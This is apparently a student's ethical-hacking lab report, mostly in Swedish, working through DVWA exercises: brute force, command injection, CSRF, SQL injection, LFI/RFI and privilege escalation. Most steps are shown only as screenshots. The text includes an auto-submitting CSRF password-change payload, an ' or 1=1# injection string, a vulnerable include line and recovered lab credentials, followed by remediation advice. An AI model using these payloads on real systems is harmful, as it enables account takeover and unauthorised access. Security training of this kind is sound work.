## Etisk hackning labb 3 - Pelle

### 3.1.1 General procedure to begin (other ways as described above exist)
![image](Bilder/1.png)

![image](Bilder/2.png)

![image](Bilder/3.png)

### 3.1.2 DVWA exercises

a)  
Brute Force
![image](Bilder/4.png)

![image](Bilder/5.png)

Fan vad det här bråkade.  
Testade först med hydra som jag har använt tidigare. Fick inte alls till det.  
Sen gick jag över till wfuzz. Ja det bråkade ju med en massa.  
Följde guider till höger och vänster utan att få det att fungera som jag ville, innan jag hittade --hs som blev lösningen på mina problem.  

b)  
Hittade detta i help/help.php

"Objective

		

Remotely, find out the user of the web service on the OS, as well as the machines hostname via RCE."

![image](Bilder/6.png)

![image](Bilder/7.png)


c)
![image](Bilder/8.png)

```js
document.write(`
<form action="http://192.168.160.129/1.1/vulnerabilities/csrf/" method="GET">
  <input type="hidden" name="password_new" value="password">
  <input type="hidden" name="password_conf" value="password">
  <input type="hidden" name="Change" value="Change">
</form>
<script>document.forms[0].submit();</script>
`);
```

d)
![image](Bilder/9.png)

e)
![image](Bilder/10.png)

![image](Bilder/11.png)

f)
![image](Bilder/12.png)

![image](Bilder/13.png)

![image](Bilder/14.png)

g)
![image](Bilder/15.png)

h)
![image](Bilder/16.png)

i)
![image](Bilder/17.png)

### 3.2.1 SQL injection

a)  
`' or 1=1#`

b)
![image](Bilder/18.png)

### 3.2.2 LFI (Local File Inclusion)
a)
![image](Bilder/19.png)

b)
![image](Bilder/20.png)

### 3.2.3 RFI (Remote File Inclusion)
a)
![image](Bilder/21.png)

![image](Bilder/22.png)

![image](Bilder/23.png)

![image](Bilder/24.png)

![image](Bilder/25.png)

b)   
![image](Bilder/26.png)

Hittade bobbys credentials i /var/www/html/1.2/databaseConn.php. Den är väl inte så mycket mer att att beskriva än bilden visar.

### 3.2.4 Attack summary report 

a)  
#### SQL injection:   
Användarinmatningen läggs direkt i SQL-förfrågan. Jag kan alltså skriva saker som skickad direkt i query.  
**Lösning:** Borde vara prepared statements istället. Man låser SQL-strukturen först, sedan lägger man på parametern som skickas in.  

####  LFI:  
Tar emot dynamiska filvägar som indata utan att validera. Dvs det finns en `include("$_GET['page']");` och ingen validering för vad page kan vara sker.  
**Lösning:** En white list med tillåtna filer löser problemet. Om man försöker mata in något annat så kastas det bara bort.  

#### RFI:  
Samma som LFI, men med tillägget att `allow_url_include = On` vilket gör att man även kan få servern att hämta och köra filer.
**Lösning:** Inaktivera `allow_url_include` löser det problemet. Whitelisten löser båda problemen.

#### Privilege escalation:  
Credentials låg öppet i en fil.  
**Lösning:** Kryptera filer med credentials, inte ha en användare med fulla rättigheter.
Sen var ju systemet inte uppdaterat, så hade jag letat vidare hade det säkert gått att hitta vägar in som patchar hade stängt.

b)  
root: system-administration  
bobby: strongpass
